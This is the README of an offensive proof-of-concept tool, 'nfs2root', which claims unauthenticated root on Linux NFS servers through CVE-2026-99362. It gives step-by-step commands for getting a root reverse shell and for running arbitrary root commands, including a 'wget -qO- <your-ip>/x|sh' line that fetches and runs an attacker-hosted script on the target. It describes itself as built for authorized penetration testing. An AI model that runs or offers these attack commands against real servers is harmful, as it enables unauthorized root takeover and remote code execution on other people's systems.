# NFS2ROOT — CVE-2026-99362

*NFS root exploit / privilege escalation proof-of-concept (PoC) — Python 3, no
dependencies, Linux, offsec / pentest lab use.*

`Python 3` · `no dependencies` · `Linux` · `tested on Debian 11`

A demonstration tool that takes **root** on a Linux file server vulnerable to
the NFS bug **CVE-2026-99362**, with no account and no password.

> [!WARNING]
> Authorized testing only. Exploitation can crash the target server: use a test
> machine, not production.

## Quick start

```sh
git clone https://github.com/Anhydrite/nfs2root && cd nfs2root
chmod +x nfs2root.py

./nfs2root.py <server> scan                                  # vulnerable?
./nfs2root.py <server> --shell-host <your-ip> --shell-port 4444   # root shell
```

```
EXPLOIT COMPLETE
ROOT
uid=0(root) ...
```

A run takes a few seconds to a minute.

## Install

- Python 3 on your machine (standard library only — nothing to `pip install`);
- the server's **port 2049** reachable;
- an NFS export on the server, default `/srv/nfs/shared`. The default path
  writes into it; see [read-only export](#troubleshooting) if it is read-only.

## Usage

### Interactive root shell

```sh
./nfs2root.py <server> --shell-host <your-ip> --shell-port 4444
```

Replace `<server>` with the target address and `<your-ip>` with an address the
target can reach. The shell opens directly in your terminal: you do not need
`nc`, and you should not start anything yourself on port 4444.

### Root proof (no shell)

```sh
./nfs2root.py <server>
```

Prints the `EXPLOIT COMPLETE / ROOT` banner with `uid=0(root)`.

### Check whether the server is vulnerable

```sh
./nfs2root.py <server> scan
```

Only checks the server without attempting to get root. Always start here.

### A different export directory

```sh
./nfs2root.py <server> --export /path/on/the/server
```

This is the path **as the server sees it** (for example `/export/nfs`), not
where you mounted it locally. The tool drops its helper there and reads the
proof back from the same place.

## Options

| Option | Default | Effect |
| --- | --- | --- |
| `--shell-host IP` | — | address the target connects back to (interactive shell) |
| `--shell-port N` | — | port the shell opens on; the tool listens, you start nothing |
| `--export DIR` | `/srv/nfs/shared` | export path as seen by the server |
| `--cmd 'SH'` | — | command run by the server's `/bin/sh -c` (27 chars max) |
| `--verbose` | off | show the details of each step |
| `--help` | — | the few useful options, plus advanced tuning flags |

Advanced users have tuning options (sessions, spray, retries, timeouts, JSONL
output); `--help` lists them.

## Troubleshooting

If something is wrong, the tool says so clearly and stops.

### The run ends as `FAILED`

A custom `--cmd` that does not write `<dir>/p` ends the run as `FAILED` even
though the command ran. Judge it by its effect, not by the exit banner.

### The export is read-only

Nothing has to be written to it: the forged request runs the server's own
`/bin/sh -c <cmd>`, and `--cmd` sets that command (27 characters max):

```sh
# root writes the proof locally in the export; the tool reads it back over NFS
./nfs2root.py <server> --cmd 'id>/srv/nfs/shared/p'

# full reverse shell: fetch and run a script from your machine
./nfs2root.py <server> --cmd 'wget -qO- <your-ip>/x|sh'
```

The first one works because the command runs as root on the server: the export
being read-only for NFS clients does not stop local root from writing into it.
Adapt the path; `--cmd` is limited to 27 characters.

`x` is a script on your machine, served over HTTP, and can contain the full
reverse shell (hardcode the callback address in it). If a script is already
readable on the export, `--cmd 'sh /path/on/server/x'` also works.

## How it works

1. connect to the server's NFS service (port 2049);
2. exploit the bug to run a command as root on the server;
3. read back an `uid=0` proof file, or hand you an interactive root shell.

In `scan` mode, step 2 only checks whether the server is vulnerable.

## Tested on

Debian 11. Other distributions sharing the vulnerable NFS stack are expected to
work; report what you see.

## Legal

Authorized testing only. Use it on machines you own or have written permission
to test. Exploitation can crash the target: never run it against production.
